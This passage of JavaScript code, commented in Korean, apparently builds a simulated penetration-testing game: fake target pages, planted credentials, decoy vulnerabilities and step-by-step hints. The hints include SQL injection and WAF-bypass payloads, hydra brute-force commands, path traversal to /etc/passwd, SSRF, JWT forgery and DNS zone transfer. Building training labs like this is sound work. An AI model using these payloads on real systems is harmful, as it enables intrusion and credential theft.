    webPages['http://ubuntu-arena/gallery.php'] = webPages['http://ubuntu-arena/gallery'] = { body: galleryPage, reveals: false };
    blindSqliData = {
      dbName: org.replace(/\s/g, '_').toLowerCase() + '_db',
      table: 'users',
      cols: ['id', 'username', 'password', 'email'],
      dbVersion: '5.7.42-0ubuntu0.18.04.1',
      users: [
        { id: 1, username: 'admin', password: 'admin@' + org.split(' ')[0] + '!2024', email: 'admin@' + org.toLowerCase().replace(/\s/g, '') + '.co.kr' },
        { id: 2, username: sshUser, password: sshPw, email: sshUser + '@' + org.toLowerCase().replace(/\s/g, '') + '.co.kr' },
      ],
    };
  }
  // ── 신규 경로: 웹앱 종합 스캔 (ZAP + Skipfish + dirb) ──
  let webappScanData = null;
  if (attackPath === 'webapp_scan') {
    const mainPage = `<html><body><h1>${org} 웹사이트</h1><nav><a href="/about">회사소개</a> | <a href="/login">로그인</a> | <a href="/contact">연락처</a></nav><p>환영합니다.</p></body></html>`;
    webPages['http://ubuntu-arena/'] = webPages['http://ubuntu-arena'] = webPages['http://' + ip + '/'] = webPages['http://' + ip] = { body: mainPage, reveals: false };
    const loginForm = `<html><body><h1>${org} 로그인</h1><form action="/login" method="POST"><input name="user" placeholder="사용자"><input name="pass" type="password" placeholder="비밀번호"><button>로그인</button></form></body></html>`;
    webPages['http://ubuntu-arena/login'] = webPages['http://' + ip + '/login'] = { body: loginForm, reveals: false };
    const envFile = `DB_HOST=localhost\nDB_USER=app\nDB_PASS=${sshPw}\nSSH_USER=${sshUser}\nSSH_PASS=${sshPw}\nSECRET_KEY=changeme123`;
    webPages['http://ubuntu-arena/.env'] = webPages['http://' + ip + '/.env'] = { body: envFile, reveals: true };
    webappScanData = { hasEnv: true, envContent: envFile };
  }
  // ── 신규 경로: LDAP 사용자 열거, 웹 로그인 응답 차이 열거 ──
  let ldapData = null, webLoginData = null;
  if (attackPath === 'ldap_enum') {
    const domain = org.toLowerCase().replace(/\s/g, '') + '.local';
    const dc = domain.split('.').map(d => 'dc=' + d).join(',');
    ldapData = { domain, dc, users: [
      { dn: 'uid=admin,' + dc, uid: 'admin', cn: 'Administrator', mail: 'admin@' + domain },
      { dn: 'uid=' + sshUser + ',' + dc, uid: sshUser, cn: foot.who, mail: sshUser + '@' + domain },
      { dn: 'uid=svc-backup,' + dc, uid: 'svc-backup', cn: 'Backup Service', mail: 'backup@' + domain },
    ] };
  } else if (attackPath === 'web_login_enum') {
    const loginForm = `<html><body><h1>${org} 직원 포털</h1><form action="/login" method="POST"><input name="user" placeholder="사용자"><input name="pass" type="password" placeholder="비밀번호"><button>로그인</button></form></body></html>`;
    webPages['http://ubuntu-arena/login'] = webPages['http://' + ip + '/login'] = { body: loginForm, reveals: false };
    webLoginData = { validUser: sshUser, invalidMsg: '사용자가 존재하지 않습니다', validMsg: '비밀번호가 틀렸습니다' };
  }
  // ── 신규 경로: BurpSuite 쿠키 변조 ──
  let cookieData = null;
  if (attackPath === 'cookie_hijack') {
    const loginForm = `<html><body><h1>${org} 관리 포털</h1><form action="/login" method="POST"><input name="user" placeholder="사용자"><input name="pass" type="password" placeholder="비밀번호"><button>로그인</button></form><p>직원 계정으로 로그인하세요.</p></body></html>`;
    webPages['http://ubuntu-arena/login'] = webPages['http://' + ip + '/login'] = { body: loginForm, reveals: false };
    const adminPanel = `<html><body><h1>${org} 관리자 패널</h1><h2>서버 관리</h2><pre>── SSH 접속 정보 ──\n사용자: ${sshUser}\n비밀번호: ${sshPw}\n호스트: ubuntu-arena (${ip})\n──────────────────</pre><p>※ 이 정보는 인가된 관리자만 볼 수 있습니다.</p></body></html>`;
    webPages['http://ubuntu-arena/admin'] = webPages['http://' + ip + '/admin'] = { body: adminPanel, reveals: true };
    cookieData = { validUser: foot.who.toLowerCase().replace(/\s/g, ''), validPw: w1.toLowerCase() + '!' + (10 + Math.floor(rng() * 89)), sessionId: Array.from({ length: 32 }, () => '0123456789abcdef'[Math.floor(rng() * 16)]).join('') };
  }
  // ── 신규 경로: DB 침투(MySQL) → 자격증명 재사용으로 SSH 피벗 ──
  let dbData = null;
  if (attackPath === 'db_pentest') {
    const dbName = org.replace(/\s/g, '_').toLowerCase() + '_db';
    const fakeHash = () => '*' + Array.from({ length: 40 }, () => 'ABCDEF0123456789'[Math.floor(rng() * 16)]).join('');
    dbData = {
      mode: 'pivot',
      rootPw: (['admin1234', 'root1234', 'mysql123', 'dbpass1'])[Math.floor(rng() * 4)],
      databases: ['information_schema', 'mysql', 'performance_schema', dbName],
      tables: ['customers', 'orders', 'payment'],
      secureFilePriv: '',
      payment: [
        ['1', '고객-A', 'VISA', '**** **** **** 1111', '11/27'],
        ['2', '고객-B', 'MASTER', '**** **** **** 5454', '03/26'],
        ['3', '고객-C', 'VISA', '**** **** **** 4242', '09/28'],
      ],
      userHashes: [
        ['root', '%', fakeHash()],
        ['root', 'localhost', fakeHash()],
        ['app_ro', 'localhost', fakeHash()],
        [sshUser, 'localhost', fakeHash()],
      ],
      crackUser: sshUser, crackPw: sshPw,
      passwd: 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nmysql:x:116:122:MySQL Server,,,:/var/lib/mysql:/bin/false\n' + sshUser + ':x:1008:1008::/home/' + sshUser + ':/bin/bash\nsupport:x:1010:1010::/home/support:/bin/bash',
    };
  }
  // ── 신규 경로: SSRF, LFI, JWT 위조, DNS Zone Transfer ──
  let ssrfData = null, lfiData = null, jwtData = null, dnsData = null;
  if (attackPath === 'ssrf_pivot') {
    const previewPage = `<html><body><h1>${org} 미리보기 서비스</h1><form action="/preview" method="GET"><input name="url" placeholder="URL을 입력하세요" style="width:300px"><button>미리보기</button></form><p>외부 URL의 내용을 미리 봅니다.</p></body></html>`;
    webPages['http://ubuntu-arena/preview'] = webPages['http://' + ip + '/preview'] = { body: previewPage, reveals: false };
    const internalAdmin = `<html><body><h1>${org} 내부 관리 패널</h1><h2>서버 관리</h2><pre>── SSH 접속 정보 ──\n사용자: ${sshUser}\n비밀번호: ${sshPw}\n호스트: ubuntu-arena (${ip})\n──────────────────</pre><p>※ 내부 네트워크에서만 접근 가능합니다.</p></body></html>`;
    webPages['http://127.0.0.1:8080/admin'] = webPages['http://localhost:8080/admin'] = { body: internalAdmin, reveals: true };
    ssrfData = { internalUrl: 'http://127.0.0.1:8080/admin' };
  } else if (attackPath === 'lfi_rce') {
    const templatePage = `<html><body><h1>${org} 홈페이지</h1><nav><a href="/?page=about">회사소개</a> | <a href="/?page=contact">연락처</a> | <a href="/?page=news">소식</a></nav><p>페이지를 선택하세요.</p></body></html>`;
    webPages['http://ubuntu-arena/'] = webPages['http://ubuntu-arena'] = webPages['http://' + ip + '/'] = webPages['http://' + ip] = { body: templatePage, reveals: false };
    const passFile = sshUser + ':x:1008:1008::/home/' + sshUser + ':/bin/bash';
    lfiData = { passFile, pwFile: '/home/' + sshUser + '/.ssh_pass', pwContent: sshPw };
  } else if (attackPath === 'jwt_forge') {
    const loginPage = `<html><body><h1>${org} API 포털</h1><form action="/api/login" method="POST"><input name="user" placeholder="사용자"><input name="pass" type="password" placeholder="비밀번호"><button>로그인</button></form><p>API 인증 토큰을 발급받으세요.</p></body></html>`;
    webPages['http://ubuntu-arena/api/login'] = webPages['http://' + ip + '/api/login'] = { body: loginPage, reveals: false };
    const weakSecret = (['secret', 'password', 'key123', '123456', 'admin'])[Math.floor(rng() * 5)];
    const adminPanel = `<html><body><h1>${org} 관리자 API</h1><pre>── 서버 접속 정보 ──\n사용자: ${sshUser}\n비밀번호: ${sshPw}\n──────────────────</pre></body></html>`;
    webPages['http://ubuntu-arena/api/admin'] = webPages['http://' + ip + '/api/admin'] = { body: adminPanel, reveals: true };
    jwtData = { weakSecret, userPayload: { sub: 'guest', role: 'user', iat: Math.floor(Date.now() / 1000) } };
  } else if (attackPath === 'dns_zone') {
    const domain = org.toLowerCase().replace(/\s/g, '') + '.local';
    const hiddenHost = 'admin-panel.' + domain;
    const adminPage = `<html><body><h1>${org} 관리 시스템</h1><pre>── 접속 정보 ──\n사용자: ${sshUser}\n비밀번호: ${sshPw}\n──────────────</pre></body></html>`;
    webPages['http://' + hiddenHost] = webPages['http://' + hiddenHost + '/'] = { body: adminPage, reveals: true };
    dnsData = { domain, records: [
      { name: 'ubuntu-arena.' + domain, type: 'A', value: ip },
      { name: hiddenHost, type: 'A', value: '10.66.' + (1 + Math.floor(rng() * 254)) + '.200' },
      { name: 'mail.' + domain, type: 'MX', value: '10 mail.' + domain },
      { name: 'ns1.' + domain, type: 'NS', value: 'ns1.' + domain },
      { name: 'db-internal.' + domain, type: 'A', value: '10.66.' + (1 + Math.floor(rng() * 254)) + '.50' },
    ] };
  }
  // ── 토끼굴(rabbit hole): 미끼 서비스 ──
  let rabbitHoles = null;
  if (rng() > .5) {
    const rh = [];
    if (rng() > .4) rh.push({ port: 3128, svc: 'squid-http', trap: 'proxy-auth' });
    if (rng() > .5) rh.push({ port: 8443, svc: 'https-alt', trap: 'self-signed' });
    if (rng() > .6) rh.push({ port: 9090, svc: 'zeus-admin', trap: 'fake-panel' });
    if (rh.length) rabbitHoles = rh;
  }
  // ── 미끼 취약점(decoy): 그럴듯하지만 막다른 길 — 난이도별로 섞어 '진짜 경로 식별(열거)'을 요구 ──
  // 쉬움은 genExtPhase 자체를 호출하지 않으므로(ext=null) 자동으로 0개. 보통 1개, 어려움 2개.
  const decoyCount = { normal: 1, hard: 2 }[diffKey] || 0;
  let decoys = null;
  if (decoyCount > 0) {
    const pool = ['decoy_portal', 'decoy_backup', 'decoy_git', 'decoy_phpinfo'].slice().sort(() => rng() - 0.5);
    decoys = [];
    pool.slice(0, decoyCount).forEach(dk => {
      if (dk === 'decoy_portal') {
        webPages['http://ubuntu-arena/portal/login'] = webPages['http://ubuntu-arena/portal'] = webPages['http://ubuntu-arena/portal/'] =
          { body: `<!doctype html>\n<html lang="ko"><head><meta charset="utf-8"><title>협력사 포털 — ${corp}</title></head>\n<body>\n<header><h1>협력사 포털 로그인</h1></header>\n${brNav}\n<main>\n<form action="/portal/login" method="POST">\n<input name="user" placeholder="협력사 ID">\n<input name="pass" type="password" placeholder="비밀번호">\n<button>로그인</button>\n</form>\n<!-- 2023 보안점검: 로그인 쿼리 prepared statement 적용 완료 -->\n</main>\n</body></html>`, reveals: false };
        decoys.push({ type: 'decoy_portal', path: '/portal/login', niktoNote: '로그인 폼이 발견되었습니다 (POST)', why: '입력이 파라미터화되어 SQLi 불가(2023 패치)' });
      } else if (dk === 'decoy_backup') {
        webPages['http://ubuntu-arena/backup/old_config.bak'] =
          { body: `### 이 백업은 2023년 폐기되었습니다 — 열람 금지 ###\n# 모든 자격증명은 HashiCorp Vault 로 이관되었습니다.\n# DB_HOST=(redacted)\n# DB_USER=(redacted)\n# DB_PASS=(redacted)\n# SSH_KEY=(redacted — vault read secret/ssh)\n`, reveals: false };
        decoys.push({ type: 'decoy_backup', path: '/backup/old_config.bak', niktoNote: '백업 파일이 노출되어 있습니다', why: '민감값 전부 redacted — Vault 이관된 폐기 파일' });
      } else if (dk === 'decoy_git') {
        webPages['http://ubuntu-arena/.git/config'] =
          { body: `[core]\n\trepositoryformatversion = 0\n\tbare = false\n[remote "origin"]\n\turl = git@git-internal.${corpMail}:web/legacy-site.git\n[branch "main"]\n\tremote = origin\n# legacy-site 저장소는 2022년 아카이브됨 (현재 접근 불가)`, reveals: false };
        decoys.push({ type: 'decoy_git', path: '/.git/config', niktoNote: '.git 디렉터리가 노출되어 있습니다', why: '노출된 .git이나 아카이브된 레거시 저장소 — 자격증명 없음' });
      } else if (dk === 'decoy_phpinfo') {
        webPages['http://ubuntu-arena/phpinfo.php'] =
          { body: `<!doctype html><html><head><title>phpinfo()</title></head><body>\n<h1>PHP Version 7.4.33</h1>\n<table border="1">\n<tr><td>System</td><td>Linux ubuntu-arena 5.15.0</td></tr>\n<tr><td>Server API</td><td>FPM/FastCGI</td></tr>\n<tr><td>disable_functions</td><td>exec,system,shell_exec,passthru,popen,proc_open</td></tr>\n<tr><td>open_basedir</td><td>/var/www:/tmp</td></tr>\n</table>\n<!-- 정보 노출이지만 위험 함수 비활성화 + open_basedir 적용됨 -->\n</body></html>`, reveals: false };
        decoys.push({ type: 'decoy_phpinfo', path: '/phpinfo.php', niktoNote: 'phpinfo.php 가 노출되어 있습니다 (정보 노출)', why: '위험 함수 비활성화·open_basedir로 악용 불가' });
      }
    });
    // 어려움: 진짜 단서(landing)와 '다른 페이지'에 미끼 단서를 심어 교차검증을 강제
    if (diffKey === 'hard' && decoys.length) {
      const dc = { decoy_portal: '<!-- TODO: 협력사 포털(/portal/login) SQL Injection 재점검 필요 -->', decoy_backup: '<!-- NOTE: /backup/ 에 구성 백업이 남아있음 — 자격증명 유출 우려 -->', decoy_git: '<!-- FIXME: /.git/ 가 웹에 노출됨 — 소스·자격증명 유출 위험 -->', decoy_phpinfo: '<!-- TODO: phpinfo.php 제거 필요 — 서버 정보 노출 -->' }[decoys[0].type] || '<!-- TODO: 레거시 엔드포인트 보안 점검 -->';
      const ab = webPages['http://ubuntu-arena/about.php']; if (ab) ab.body = ab.body.replace(/<\/main>/i, dc + '\n</main>');
    }
  }
  const ports = [{ port: 22, state: 'open', svc: 'ssh' }, { port: 80, state: 'open', svc: 'http' }];
  if (rng() > .5) ports.push({ port: 3306, state: 'open', svc: 'mysql' });
  if (rng() > .6) ports.push({ port: 8080, state: 'open', svc: 'http-proxy' });
  if (rng() > .4) ports.push({ port: 443, state: 'open', svc: 'https' });
  if (rng() > .5) ports.push({ port: 21, state: 'open', svc: 'ftp' });
  if (rng() > .6) ports.push({ port: 445, state: 'open', svc: 'microsoft-ds' });
  if (rng() > .6) ports.push({ port: 139, state: 'open', svc: 'netbios-ssn' });
  if (rng() > .7) ports.push({ port: 111, state: 'open', svc: 'rpcbind' });
  if (rng() > .7) ports.push({ port: 2049, state: 'open', svc: 'nfs' });
  if (rng() > .7 || attackPath === 'snmp_enum') ports.push({ port: 161, state: 'open', svc: 'snmp' });
  if (rng() > .7 || attackPath === 'x11_spy') ports.push({ port: 6000, state: 'open', svc: 'X11' });
  if (rng() > .7 || attackPath === 'nfs_mount') { ports.push({ port: 2049, state: 'open', svc: 'nfs' }); if (!ports.some(p => p.port === 111)) ports.push({ port: 111, state: 'open', svc: 'rpcbind' }); }
  if (attackPath === 'ftp_upload') { if (!ports.some(p => p.port === 21)) ports.push({ port: 21, state: 'open', svc: 'ftp' }); }
  if (attackPath === 'sqli_login' || attackPath === 'sqli_union' || attackPath === 'db_pentest') { if (!ports.some(p => p.port === 3306)) ports.push({ port: 3306, state: 'open', svc: 'mysql' }); }
  if (attackPath === 'nosql_noauth') { ports.push({ port: 27017, state: 'open', svc: 'mongodb' }); }
  if (attackPath === 'web_recon') { ports.push({ port: 25, state: 'open', svc: 'smtp' }); ports.push({ port: 79, state: 'open', svc: 'finger' }); }
  if (attackPath === 'ldap_enum') { ports.push({ port: 389, state: 'open', svc: 'ldap' }); }
  if (attackPath === 'cookie_hijack') { if (!ports.some(p => p.port === 8080)) ports.push({ port: 8080, state: 'open', svc: 'http-proxy' }); }
  if (attackPath === 'ssrf_pivot') { if (!ports.some(p => p.port === 8080)) ports.push({ port: 8080, state: 'filtered', svc: 'http-proxy' }); }
  if (attackPath === 'dns_zone') { ports.push({ port: 53, state: 'open', svc: 'domain' }); }
  if (attackPath === 'jwt_forge') { if (!ports.some(p => p.port === 8080)) ports.push({ port: 8080, state: 'open', svc: 'http-proxy' }); }
  if (attackPath === 'blind_sqli') { if (!ports.some(p => p.port === 3306)) ports.push({ port: 3306, state: 'open', svc: 'mysql' }); }
  if (attackPath === 'webapp_scan') { if (!ports.some(p => p.port === 8080)) ports.push({ port: 8080, state: 'open', svc: 'http-proxy' }); if (!ports.some(p => p.port === 443)) ports.push({ port: 443, state: 'open', svc: 'https' }); }
  if (rabbitHoles) rabbitHoles.forEach(rh => ports.push({ port: rh.port, state: 'open', svc: rh.svc }));
  const seen = new Set(); const uniqPorts = ports.filter(p => seen.has(p.port) ? false : (seen.add(p.port), true));
  uniqPorts.sort((a, b) => a.port - b.port);
  const hashSalt = '$6$' + Math.random().toString(36).slice(2, 10);
  const crackedHash = hashSalt + '$' + Array.from({ length: 64 }, () => 'abcdef0123456789'[Math.floor(rng() * 16)]).join('');
  const hashFile = 'shadow_' + sshUser + '.txt';
  const PATH_LABELS = { web_recon: '사용자 열거', brute_force: '비밀번호 크랙', web_vuln: '취약점 스캔', dir_enum: '경로 탐색', snmp_enum: 'SNMP 열거', x11_spy: 'X11 첩보', nfs_mount: 'NFS 탐색', ftp_upload: 'FTP 업로드', sqli_login: 'SQL Injection 로그인', sqli_union: 'UNION SQLi (sqlmap)', nosql_noauth: 'NoSQL 무인증', db_pentest: 'DB 침투', ldap_enum: 'LDAP 열거', web_login_enum: '웹 로그인 열거', cookie_hijack: '쿠키 변조', ssrf_pivot: 'SSRF 내부 피벗', lfi_rce: 'LFI 파일 읽기', jwt_forge: 'JWT 토큰 위조', dns_zone: 'DNS Zone Transfer', blind_sqli: 'Blind SQL Injection', webapp_scan: '웹앱 종합 스캔' };
  const PATH_STEP2 = { web_recon: 'SMTP VRFY, WordPress REST API, 또는 finger로 사용자를 열거하세요', brute_force: '약한 비밀번호를 사전 공격으로 크랙하세요', web_vuln: '웹 취약점을 스캔해 노출된 설정 파일을 찾으세요', dir_enum: '숨겨진 디렉터리를 탐색해 백업 파일을 찾으세요', snmp_enum: 'SNMP로 사용자 계정을 열거하세요', x11_spy: 'X11 접근을 확인하고 화면을 감시하세요', nfs_mount: 'NFS 공유에서 인증 정보를 찾으세요', ftp_upload: 'FTP로 익스플로잇을 업로드하세요', sqli_login: "웹 로그인 폼에 SQL Injection(' OR 1=1 --)을 시도하세요", sqli_union: 'sqlmap으로 SQL Injection 취약점을 찾고 DB를 덤프하세요', nosql_noauth: 'MongoDB에 인증 없이 접속해 사용자 정보를 추출하세요', db_pentest: 'hydra로 MySQL root를 크랙하고 접속해, 계정 해시 덤프·FILE 권한으로 자격증명을 확보하세요', ldap_enum: 'ldapsearch로 LDAP 디렉터리에서 사용자를 열거하세요', web_login_enum: '로그인 폼의 에러 메시지 차이로 유효 계정을 찾은 뒤, hydra로 비밀번호를 크랙하세요', cookie_hijack: 'BurpSuite로 HTTP 요청을 가로채서 쿠키를 변조하고 관리자 패널에 접근하세요', ssrf_pivot: '웹 앱의 URL 미리보기 기능을 이용해 SSRF로 내부 관리 패널에 접근하세요', lfi_rce: '웹 페이지의 ?page= 파라미터에 경로 순회(../../)를 시도해 서버 파일을 읽으세요', jwt_forge: 'JWT 토큰을 디코드하고 약한 비밀키를 크랙해 관리자 토큰을 위조하세요', dns_zone: 'DNS zone transfer(dig axfr)로 숨겨진 내부 호스트를 열거하세요', blind_sqli: '갤러리 웹앱의 URL 파라미터(?id=)에 SQL Injection을 시도하고, Blind 기법으로 DB 정보를 추출하세요', webapp_scan: 'ZAP, Skipfish, dirb 등 웹 스캐너로 종합 취약점 스캔을 실행해 노출된 설정 파일을 찾으세요' };
  // 미지 스택: 의뢰서 2단계도 난이도로 조절. 쉬움=정확한 기법 명시 · 보통=영역만 · 어려움=직접 열거로 식별
  const step2 = diffKey === 'easy' ? PATH_STEP2[attackPath]
    : diffKey === 'normal' ? ('정찰 결과(nmap -sV·whatweb·소스 보기)로 ' + (PLANT_AREA[attackPath] || '취약한 기능') + ' 쪽의 진입점을 찾아 침투하세요 (그럴듯한 미끼 단서에 주의)')
    : '대상 스택은 미지입니다 — nmap -sV·whatweb·nikto·dirb·소스 보기로 열린 서비스와 입력 지점을 직접 열거해 취약한 벡터를 식별하고 침투하세요 (일부 단서는 막다른 길=미끼입니다)';
  const missionNote = '[ 모의침투 의뢰서 ]\n대상: www.ubuntu-arena.com (ubuntu-arena / ' + ip + ')\n의뢰: ' + org + '(주) · ' + th.svc + '\n범위: 위 호스트 1대 · 목표 /root/flag.txt 획득\n\n1단계: nmap으로 열린 포트를 확인하세요\n1.5단계: firefox 로 www.ubuntu-arena.com 을 둘러보고, 페이지 "소스 보기"에서 진입점 단서를 찾으세요\n2단계: ' + step2 + '\n3단계: 취약한 계정으로 SSH 접속하세요\n4단계: 서버 내에서 관리자 권한을 탈취하세요\n5단계: /root/flag.txt를 읽으세요';
  // 어려움: HUD 목표 라벨도 기법 이름을 숨겨 '직접 발견'을 강제(쉬움·보통은 그대로 노출)
  const goal1Label = diffKey === 'hard' ? '🔓 초기 침투 벡터 확보' : PATH_LABELS[attackPath];
  const h0 = [{ d: '🔎 대상 서버의 열린 포트를 먼저 확인해요. nmap ubuntu-arena 또는 nmap ' + ip + ' 를 실행하세요.' }, { d: 'nmap으로 SSH(22)와 HTTP(80) 포트가 열려 있는 것을 확인할 수 있어요.' }, { d: '이 명령으로 포트를 스캔해요.', cmd: 'nmap ubuntu-arena' }];
  const h1 = attackPath === 'web_recon'
    ? [{ d: '🔎 사용자 열거 방법: SMTP VRFY(25/tcp), WordPress REST API, finger(79/tcp) 중 하나를 사용해 보세요.' }, { d: 'finger @ubuntu-arena, curl http://ubuntu-arena/wp-json/wp/v2/users, 또는 telnet ubuntu-arena 25 → VRFY 로 사용자를 열거할 수 있어요.' }, { d: 'WordPress REST API로 사용자를 열거해요.', cmd: 'curl http://ubuntu-arena/wp-json/wp/v2/users' }]
    : attackPath === 'brute_force'
    ? [{ d: '🔎 사용자 이름은 finger @ubuntu-arena 로 알 수 있어요. 비밀번호는? hydra로 사전 공격을 시도해 보세요.' }, { d: 'hydra -l ' + sshUser + ' -P wordlist ssh://ubuntu-arena 로 약한 비밀번호를 찾을 수 있어요.' }, { d: '이 명령으로 비밀번호를 크랙해요.', cmd: 'hydra -l ' + sshUser + ' -P wordlist ssh://ubuntu-arena' }]
    : attackPath === 'web_vuln'
    ? [{ d: '🔎 웹 서버에 취약점이 없나요? nikto -h ubuntu-arena 로 스캔해 보세요.' }, { d: 'nikto 결과에 /.env 파일이 노출되었다고 나와요. curl http://ubuntu-arena/.env 로 확인해 보세요.' }, { d: '이 명령으로 노출된 설정 파일을 확인해요.', cmd: 'curl http://ubuntu-arena/.env' }]
    : attackPath === 'snmp_enum'
    ? [{ d: '🔎 SNMP(161/udp) 포트가 열려 있어요. snmp-check로 시스템 정보를 수집해 보세요.' }, { d: 'snmp-check ubuntu-arena 결과에 사용자 계정 목록이 나와요.' }, { d: '이 명령으로 SNMP 열거를 해요.', cmd: 'snmp-check ubuntu-arena' }]
    : attackPath === 'x11_spy'
    ? [{ d: '🔎 X11(6000/tcp) 포트가 열려 있어요. nmap --script=x11-access로 접근 가능 여부를 확인해 보세요.' }, { d: 'xhost+가 걸려 있으면 xwd로 화면을 캡처하거나 xspy로 키입력을 엿볼 수 있어요.' }, { d: '이 명령으로 X11 접근을 확인해요.', cmd: 'nmap --script=x11-access -p 6000 ubuntu-arena' }]
    : attackPath === 'nfs_mount'
    ? [{ d: '🔎 NFS(2049/tcp) 포트가 열려 있어요. showmount로 공유 디렉터리를 확인해 보세요.' }, { d: 'showmount -e ubuntu-arena 결과에 공유 경로가 나와요. mount로 마운트한 뒤 파일을 탐색하세요.' }, { d: '이 명령으로 NFS 공유를 확인해요.', cmd: 'showmount -e ubuntu-arena' }]
    : attackPath === 'ftp_upload'
    ? [{ d: '🔎 FTP(21/tcp) 포트가 열려 있어요. FTP로 접속해 타겟 서버에 익스플로잇을 업로드하세요.' }, { d: 'ftp ubuntu-arena 로 접속해 ' + sshUser + '/' + sshPw + ' 로 로그인한 뒤, put 명령으로 exp.tar.Z를 업로드하세요.' }, { d: '이 명령으로 FTP에 접속하세요.', cmd: 'ftp ubuntu-arena' }]
    : attackPath === 'sqli_login'
    ? [{ d: "🔎 웹 로그인 폼이 있어요. SQL Injection을 시도해 보세요. curl http://ubuntu-arena/login 으로 폼을 확인하세요." }, { d: "따옴표로 문자열을 닫고(') 항상 참 조건(OR 1=1)을 넣은 뒤 뒤쪽은 주석(-- -)으로 처리해요. 어려움 모드는 WAF(ModSecurity)가 naive 패턴을 막으니 인라인 주석(OR/**/1=1)·대소문자(oR)로 우회하세요." }, { d: '이 명령으로 로그인 폼에 SQLi를 시도해요.', cmd: "curl -d \"user=' OR 1=1 -- -&pass=x\" http://ubuntu-arena/login" }]
    : attackPath === 'sqli_union'
    ? [{ d: '🔎 검색 페이지(/search?q=)가 있어요. 수동이라면 q에 \' 를 넣어 구문 오류(취약점)를 확인하세요. 자동화는 sqlmap(빠르지만 시끄러움).' }, { d: "수동: curl \"http://ubuntu-arena/search?q=x' ORDER BY 4-- -\" 로 컬럼 수를 찾고(오류 나는 숫자-1 = 3개), q=x' UNION SELECT username,password,email FROM users-- - 로 password를 표시 컬럼에 끌어오세요. 어려움은 WAF가 UNION SELECT를 막으니 UN/**/ION SE/**/LECT 로 우회. 자동화는 sqlmap -u ... --dump." }, { d: '수동으로 컬럼 수를 먼저 알아내요.', cmd: 'curl "http://ubuntu-arena/search?q=x\' ORDER BY 4-- -"', cmd2: 'curl "http://ubuntu-arena/search?q=x\' UNION SELECT username,password,email FROM users-- -"' }]
    : attackPath === 'nosql_noauth'
    ? [{ d: '🔎 MongoDB(27017) 포트가 열려 있어요. mongo 명령으로 인증 없이 접속해 보세요.' }, { d: 'mongo --host ubuntu-arena 로 접속하면 인증 없이 DB에 들어갈 수 있어요.' }, { d: '이 명령으로 MongoDB에 접속해요.', cmd: 'mongo --host ubuntu-arena' }]
    : attackPath === 'db_pentest'
    ? [{ d: '🔎 MySQL(3306)이 외부에 열려 있어요. hydra로 root 비밀번호를 크랙해 보세요.' }, { d: 'hydra -l root -P wordlist mysql://ubuntu-arena 로 크랙한 뒤, mysql로 접속해 mysql.user 해시를 덤프하고 john으로 크랙하면 재사용된 계정을 찾을 수 있어요.' }, { d: '이 명령으로 MySQL root를 크랙해요.', cmd: 'hydra -l root -P /usr/share/wordlists/rockyou.txt mysql://ubuntu-arena' }]
    : attackPath === 'ldap_enum'
    ? [{ d: '🔎 LDAP(389/tcp) 포트가 열려 있어요. ldapsearch로 익명 바인딩을 시도해 사용자를 열거하세요.' }, { d: 'ldapsearch -x -H ldap://ubuntu-arena -b "' + (ldapData ? ldapData.dc : 'dc=local') + '" "(objectClass=person)" uid 로 사용자 목록을 얻을 수 있어요.' }, { d: '이 명령으로 LDAP 사용자를 열거해요.', cmd: 'ldapsearch -x -H ldap://ubuntu-arena -b "' + (ldapData ? ldapData.dc : 'dc=local') + '" "(objectClass=person)" uid' }]
    : attackPath === 'web_login_enum'
    ? [{ d: '🔎 로그인 폼이 있어요. 존재하지 않는 사용자와 존재하는 사용자로 각각 로그인해 에러 메시지 차이를 확인하세요.' }, { d: '"aaa" 같은 사용자로 시도하면 "사용자가 존재하지 않습니다", 실제 사용자로 시도하면 "비밀번호가 틀렸습니다"라고 나와요.' }, { d: '이 명령으로 존재하지 않는 사용자를 먼저 테스트해요.', cmd: 'curl -d "user=aaa&pass=test" http://ubuntu-arena/login' }]
    : attackPath === 'cookie_hijack'
    ? [{ d: '🔎 웹 로그인 폼을 확인하세요. curl http://ubuntu-arena/login 으로 폼을 확인한 뒤, BurpSuite로 프록시를 설정하세요.' }, { d: 'burpsuite를 실행하고 intercept on 으로 가로채기를 켠 뒤, 로그인 요청을 보내면 쿠키를 볼 수 있어요.' }, { d: '이 명령으로 프록시를 시작해요.', cmd: 'burpsuite' }]
    : attackPath === 'ssrf_pivot'
    ? [{ d: '🔎 웹 앱에 URL 미리보기/프록시 기능이 있어요. curl http://ubuntu-arena/preview?url= 파라미터를 확인해 보세요.' }, { d: 'url 파라미터에 내부 주소(http://127.0.0.1:8080/admin)를 넣어 SSRF로 내부 관리 패널에 접근할 수 있어요.' }, { d: '이 명령으로 SSRF를 시도해요.', cmd: 'curl "http://ubuntu-arena/preview?url=http://127.0.0.1:8080/admin"' }]
    : attackPath === 'lfi_rce'
    ? [{ d: '🔎 웹 페이지에 ?page= 파라미터가 있어요. 경로 순회(../../)를 시도해 서버 파일을 읽어 보세요.' }, { d: 'curl "http://ubuntu-arena/view?page=../../etc/passwd" 로 /etc/passwd를 읽을 수 있어요. SSH 키나 설정 파일도 시도해 보세요.' }, { d: '이 명령으로 LFI를 시도해요.', cmd: 'curl "http://ubuntu-arena/view?page=../../etc/passwd"' }]
    : attackPath === 'jwt_forge'
    ? [{ d: '🔎 로그인 후 JWT 토큰이 발급돼요. curl로 로그인하고 응답의 토큰을 확인해 보세요.' }, { d: 'JWT를 base64 디코드하면 헤더와 페이로드가 보여요. 약한 비밀키(secret, password 등)로 서명을 위조해 role:admin 토큰을 만드세요.' }, { d: '이 명령으로 로그인해 JWT를 받으세요.', cmd: 'curl -d "user=guest&pass=guest" http://ubuntu-arena:8080/api/login' }]
    : attackPath === 'dns_zone'
    ? [{ d: '🔎 DNS(53/tcp) 포트가 열려 있어요. dig axfr로 zone transfer를 시도해 숨겨진 호스트를 찾으세요.' }, { d: 'dig axfr @ubuntu-arena ' + (dnsData ? dnsData.domain : 'arena.local') + ' 결과에 내부 관리 호스트가 나와요.' }, { d: '이 명령으로 DNS zone transfer를 시도해요.', cmd: 'dig axfr @ubuntu-arena ' + (dnsData ? dnsData.domain : 'arena.local') }]
    : attackPath === 'blind_sqli'
